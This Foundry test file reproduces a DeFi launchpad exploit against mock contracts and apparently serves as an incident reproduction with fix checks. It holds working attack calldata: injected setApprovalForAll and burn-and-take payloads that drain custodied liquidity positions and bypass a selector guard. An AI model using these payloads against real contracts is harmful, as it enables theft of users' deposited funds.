// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import { Test } from "forge-std/Test.sol";

import { LaunchpadFactoryAuto } from "../src/LaunchpadFactoryAuto.sol";
import { LaunchpadFactoryAutoFixed } from "../src/LaunchpadFactoryAutoFixed.sol";
import { LaunchpadFactoryAutoSelectorGuarded } from "../src/LaunchpadFactoryAutoSelectorGuarded.sol";
import { LaunchpadFactoryBase } from "../src/LaunchpadFactoryBase.sol";
import { UnistreetsLocalAttack } from "../src/UnistreetsLocalAttack.sol";
import { IERC20 } from "../src/interfaces/IERC20.sol";
import { IPositionManager, PoolKey } from "../src/interfaces/IPositionManager.sol";
import { IUnistreetsFactory } from "../src/interfaces/IUnistreetsFactory.sol";
import { MockERC20 } from "../src/mocks/MockERC20.sol";
import { MockPositionManager } from "../src/mocks/MockPositionManager.sol";

contract UnistreetsTest is Test {
    MockERC20 internal usdc;
    MockERC20 internal weth;
    MockPositionManager internal posm;
    LaunchpadFactoryAuto internal factory;
    LaunchpadFactoryAutoFixed internal fixedFactory;

    address internal victimA = address(0xA11CE);
    address internal victimB = address(0xB0B);
    address internal victimC = address(0xC0FFEE);
    address internal victimD = address(0xD00D);
    address internal victimE = address(0xE0E0);
    address internal attacker = address(0xBAD);

    bytes32 internal constant SALT_A = keccak256("unistreets-victim-a");
    bytes32 internal constant SALT_B = keccak256("unistreets-victim-b");
    bytes32 internal constant SALT_C = keccak256("unistreets-victim-c");
    bytes32 internal constant CPOC_SALT = 0xbd28cbac70a00af863747d3d417bf978587d808789d912874b92f6f45c473354;

    uint256 internal constant USDC_A = 10_000_000_000; // 10,000.000000 USDC
    uint256 internal constant USDC_B = 7_743_907_229; // 7,743.907229 USDC
    uint256 internal constant WETH_C = 7_209_570_881_911_319; // 0.007209570881911319 WETH
    uint256 internal constant TOTAL_USDC = 17_743_907_229; // exact incident USDC
    uint256 internal constant SEED = 1_000_000e18;
    uint160 internal constant SQRT_PRICE_1_1 = 79_228_162_514_264_337_593_543_950_336;

    address internal tokenA;
    address internal tokenB;
    address internal tokenC;
    uint256 internal idA;
    uint256 internal idB;
    uint256 internal idC;

    function setUp() public {
        usdc = new MockERC20("USD Coin", "USDC", 6);
        weth = new MockERC20("Wrapped Ether", "WETH", 18);
        posm = new MockPositionManager();
        factory = new LaunchpadFactoryAuto(IPositionManager(address(posm)));
        fixedFactory = new LaunchpadFactoryAutoFixed(IPositionManager(address(posm)));

        usdc.mint(victimA, USDC_A);
        usdc.mint(victimB, USDC_B);
        weth.mint(victimC, WETH_C);

        (tokenA, idA) = _launchVulnerable(victimA, "Victim A", "VICA", SALT_A, address(usdc), USDC_A);
        (tokenB, idB) = _launchVulnerable(victimB, "Victim B", "VICB", SALT_B, address(usdc), USDC_B);
        (tokenC, idC) = _launchVulnerable(victimC, "Victim C", "VICC", SALT_C, address(weth), WETH_C);
    }

    function testCustodyBeforeAttack() public view {
        assertEq(posm.ownerOf(idA), address(factory));
        assertEq(posm.ownerOf(idB), address(factory));
        assertEq(posm.ownerOf(idC), address(factory));
        assertEq(posm.balanceOf(address(factory)), 3);
        assertEq(usdc.balanceOf(address(posm)), TOTAL_USDC);
        assertEq(weth.balanceOf(address(posm)), WETH_C);
        assertFalse(posm.isApprovedForAll(address(factory), attacker));
    }

    function testInjectionGrantsOperator() public {
        bytes memory initCalldata = _cpocInitCalldataFor(factory);
        bytes memory modifyCalldata =
            abi.encodeWithSelector(IPositionManager.setApprovalForAll.selector, attacker, true);

        vm.prank(attacker);
        factory.launch(_cpocParams(), initCalldata, modifyCalldata, _emptySeedBuys());

        assertTrue(posm.isApprovedForAll(address(factory), attacker));
        assertEq(posm.balanceOf(address(factory)), 3);
        assertEq(usdc.balanceOf(attacker), 0);
        assertEq(weth.balanceOf(attacker), 0);
    }

    function testExploitDrainsCustodiedPositions() public {
        (uint256[] memory ids, address[] memory cur0, address[] memory cur1) = _victimPositions();

        vm.startPrank(attacker, attacker);
        UnistreetsLocalAttack attack =
            new UnistreetsLocalAttack(factory, IPositionManager(address(posm)), address(usdc), address(weth));
        vm.stopPrank();

        attack.attack(ids, cur0, cur1);

        emit log_named_decimal_uint("local attacker USDC gain", usdc.balanceOf(attacker), 6);
        emit log_named_decimal_uint("local attacker WETH gain", weth.balanceOf(attacker), 18);
        emit log_named_uint("local factory custody after", posm.balanceOf(address(factory)));

        assertEq(usdc.balanceOf(attacker), TOTAL_USDC);
        assertEq(weth.balanceOf(attacker), WETH_C);
        assertEq(usdc.balanceOf(address(attack)), 0);
        assertEq(weth.balanceOf(address(attack)), 0);
        assertEq(posm.balanceOf(address(factory)), 0);
        assertTrue(posm.isApprovedForAll(address(factory), address(attack)));

        for (uint256 i; i < ids.length; i++) {
            (,,,,, bool burned) = posm.getPosition(ids[i]);
            assertTrue(burned);
        }

        // The illiquid launch tokens are left in the attack contract, matching
        // the incident's treatment of the memecoin side of the positions.
        assertEq(IERC20(tokenA).balanceOf(address(attack)), SEED);
        assertEq(IERC20(tokenB).balanceOf(address(attack)), SEED);
        assertEq(IERC20(tokenC).balanceOf(address(attack)), SEED);
    }

    function testSelectorGuardStillExploitable() public {
        LaunchpadFactoryAutoSelectorGuarded guarded =
            new LaunchpadFactoryAutoSelectorGuarded(IPositionManager(address(posm)));

        uint256 victimUsdc = 1_000_000_000; // 1,000.000000 USDC
        usdc.mint(victimE, victimUsdc);
        (address guardedToken, uint256 guardedId) = _launchGuarded(
            guarded, victimE, "Guarded Victim", "GVIC", keccak256("guarded-victim"), address(usdc), victimUsdc
        );
        assertEq(guardedToken, guarded.predict(keccak256("guarded-victim")));

        (address currency0, address currency1) = _positionCurrencies(guardedId);
        bytes memory burnTake = _burnTakeCalldata(guardedId, currency0, currency1, attacker);
        bytes memory initCalldata = _cpocInitCalldataFor(guarded);

        // The selector guard accepts initializePool + modifyLiquidities. The
        // inner BURN_POSITION + TAKE_PAIR actions are not validated.
        vm.prank(attacker);
        guarded.launch(_cpocParams(), initCalldata, burnTake, _emptySeedBuys());

        assertEq(usdc.balanceOf(attacker), victimUsdc);
        assertEq(posm.balanceOf(address(guarded)), 0);
        (,,,,, bool burned) = posm.getPosition(guardedId);
        assertTrue(burned);
    }

    function testFullyFixedLaunchStillWorks() public {
        uint256 victimUsdc = 1_000_000_000; // 1,000.000000 USDC
        usdc.mint(victimD, victimUsdc);

        (address token, uint256 tokenId) =
            _launchFixed(victimD, "Fixed Victim", "FVIC", keccak256("fixed-victim"), address(usdc), victimUsdc);

        assertEq(posm.ownerOf(tokenId), address(fixedFactory));
        assertEq(posm.balanceOf(address(fixedFactory)), 1);
        assertFalse(posm.isApprovedForAll(address(fixedFactory), attacker));
        assertTrue(posm.isPoolInitialized(_poolKey(token, address(usdc))));
        assertEq(usdc.balanceOf(address(posm)), TOTAL_USDC + victimUsdc);
    }

    function testFullyFixedBlocksInjection() public {
        uint256 victimUsdc = 1_000_000_000;
        usdc.mint(victimD, victimUsdc);
        (address token, uint256 tokenId) =
            _launchFixed(victimD, "Fixed Victim", "FVIC", keccak256("fixed-victim"), address(usdc), victimUsdc);
        (address currency0, address currency1) = _positionCurrencies(tokenId);

        uint256 posmUsdcBefore = usdc.balanceOf(address(posm));

        // The attacker has no operator approval, so a direct burn fails.
        vm.prank(attacker);
        vm.expectRevert("not authorized");
        posm.modifyLiquidities(_burnTakeUnlockData(tokenId, currency0, currency1, attacker), block.timestamp + 300);

        assertEq(posm.ownerOf(tokenId), address(fixedFactory));
        assertEq(usdc.balanceOf(address(posm)), posmUsdcBefore);
        assertFalse(posm.isApprovedForAll(address(fixedFactory), attacker));

        // A malicious hook cannot be smuggled through the typed launch API.
        PoolKey memory maliciousKey =
            PoolKey({ currency0: currency0, currency1: currency1, fee: 10_000, tickSpacing: 200, hooks: attacker });
        IUnistreetsFactory.Params memory p = _params("Bad Launch", "BAD", keccak256("bad-launch"), address(usdc), SEED);
        IUnistreetsFactory.SeedBuys memory sb;

        vm.prank(attacker);
        vm.expectRevert("hooks not allowed");
        fixedFactory.launch(p, maliciousKey, SQRT_PRICE_1_1, sb);

        assertEq(posm.ownerOf(tokenId), address(fixedFactory));
        assertEq(token, fixedFactory.predict(keccak256("fixed-victim")));
    }

    function testFuzzFixedRejectsHooks(address hook) public {
        vm.assume(hook != address(0));

        IUnistreetsFactory.Params memory p = _params("Fuzz Launch", "FZ", keccak256("fuzz-launch"), address(usdc), SEED);
        PoolKey memory key =
            PoolKey({ currency0: address(usdc), currency1: address(weth), fee: 10_000, tickSpacing: 200, hooks: hook });
        IUnistreetsFactory.SeedBuys memory sb;

        vm.expectRevert("hooks not allowed");
        fixedFactory.launch(p, key, SQRT_PRICE_1_1, sb);
    }

    function _launchVulnerable(
        address victim,
        string memory name,
        string memory symbol,
        bytes32 salt,
        address payAsset,
        uint256 payAmount
    ) internal returns (address token, uint256 tokenId) {
        token = factory.predict(salt);
        bytes memory initCalldata = abi.encodeWithSelector(
            IPositionManager.initializePool.selector, _poolKey(token, payAsset), SQRT_PRICE_1_1
        );
        IUnistreetsFactory.Params memory p = _params(name, symbol, salt, payAsset, SEED);
        IUnistreetsFactory.SeedBuys memory sb;
        sb.payAsset = payAsset;
        sb.totalPayIn = payAmount;

        vm.startPrank(victim);
        IERC20(payAsset).approve(address(factory), payAmount);
        factory.launch(p, initCalldata, "", sb);
        vm.stopPrank();

        tokenId = factory.positionIdOf(token);
    }

    function _launchGuarded(
        LaunchpadFactoryAutoSelectorGuarded guarded,
        address victim,
        string memory name,
        string memory symbol,
        bytes32 salt,
        address payAsset,
        uint256 payAmount
    ) internal returns (address token, uint256 tokenId) {
        token = guarded.predict(salt);
        bytes memory initCalldata = abi.encodeWithSelector(
            IPositionManager.initializePool.selector, _poolKey(token, payAsset), SQRT_PRICE_1_1
        );
        IUnistreetsFactory.Params memory p = _params(name, symbol, salt, payAsset, SEED);
        IUnistreetsFactory.SeedBuys memory sb;
        sb.payAsset = payAsset;
        sb.totalPayIn = payAmount;

        vm.startPrank(victim);
        IERC20(payAsset).approve(address(guarded), payAmount);
        guarded.launch(p, initCalldata, "", sb);
        vm.stopPrank();

        tokenId = guarded.positionIdOf(token);
    }

    function _launchFixed(
        address victim,
        string memory name,
        string memory symbol,
        bytes32 salt,
        address payAsset,
        uint256 payAmount
    ) internal returns (address token, uint256 tokenId) {
        token = fixedFactory.predict(salt);
        PoolKey memory key = _poolKey(token, payAsset);
        IUnistreetsFactory.Params memory p = _params(name, symbol, salt, payAsset, SEED);
        IUnistreetsFactory.SeedBuys memory sb;
        sb.payAsset = payAsset;
        sb.totalPayIn = payAmount;

        vm.startPrank(victim);
        IERC20(payAsset).approve(address(fixedFactory), payAmount);
        fixedFactory.launch(p, key, SQRT_PRICE_1_1, sb);
        vm.stopPrank();

        tokenId = fixedFactory.positionIdOf(token);
    }

    function _victimPositions()
        internal
        view
        returns (uint256[] memory ids, address[] memory cur0, address[] memory cur1)
    {
        ids = new uint256[](3);
        cur0 = new address[](3);
        cur1 = new address[](3);

        ids[0] = idA;
        ids[1] = idB;
        ids[2] = idC;
        (cur0[0], cur1[0]) = _positionCurrencies(idA);
        (cur0[1], cur1[1]) = _positionCurrencies(idB);
        (cur0[2], cur1[2]) = _positionCurrencies(idC);
    }

    function _positionCurrencies(uint256 tokenId) internal view returns (address currency0, address currency1) {
        (, currency0, currency1,,,) = posm.getPosition(tokenId);
    }

    function _poolKey(address token, address payAsset) internal pure returns (PoolKey memory) {
        (address currency0, address currency1) = token < payAsset ? (token, payAsset) : (payAsset, token);
        return PoolKey({ currency0: currency0, currency1: currency1, fee: 10_000, tickSpacing: 200, hooks: address(0) });
    }

    function _params(string memory name, string memory symbol, bytes32 salt, address pairedStock, uint256 supply)
        internal
        pure
        returns (IUnistreetsFactory.Params memory p)
    {
        p = IUnistreetsFactory.Params({
            name: name,
            symbol: symbol,
            supply: supply,
            pairedStock: pairedStock,
            seedAmount: supply,
            salt: salt,
            description: "",
            image: "",
            website: "",
            twitter: "",
            holdersShare: false
        });
    }

    function _cpocParams() internal view returns (IUnistreetsFactory.Params memory) {
        return _params("constructor-poc", "CPOC", CPOC_SALT, address(weth), SEED);
    }

    function _cpocInitCalldataFor(LaunchpadFactoryBase target) internal view returns (bytes memory) {
        address cpoc = target.predict(CPOC_SALT);
        return abi.encodeWithSelector(
            IPositionManager.initializePool.selector, _poolKey(cpoc, address(weth)), SQRT_PRICE_1_1
        );
    }

    function _emptySeedBuys() internal pure returns (IUnistreetsFactory.SeedBuys memory sb) {
        return sb;
    }

    function _burnTakeUnlockData(uint256 tokenId, address currency0, address currency1, address recipient)
        internal
        pure
        returns (bytes memory)
    {
        bytes memory actions = abi.encodePacked(uint8(0x03), uint8(0x11));
        bytes[] memory params = new bytes[](2);
        params[0] = abi.encode(tokenId, uint128(0), uint128(0), bytes(""));
        params[1] = abi.encode(currency0, currency1, recipient);
        return abi.encode(actions, params);
    }

    function _burnTakeCalldata(uint256 tokenId, address currency0, address currency1, address recipient)
        internal
        view
        returns (bytes memory)
    {
        return abi.encodeWithSelector(
            IPositionManager.modifyLiquidities.selector,
            _burnTakeUnlockData(tokenId, currency0, currency1, recipient),
            block.timestamp + 300
        );
    }
}
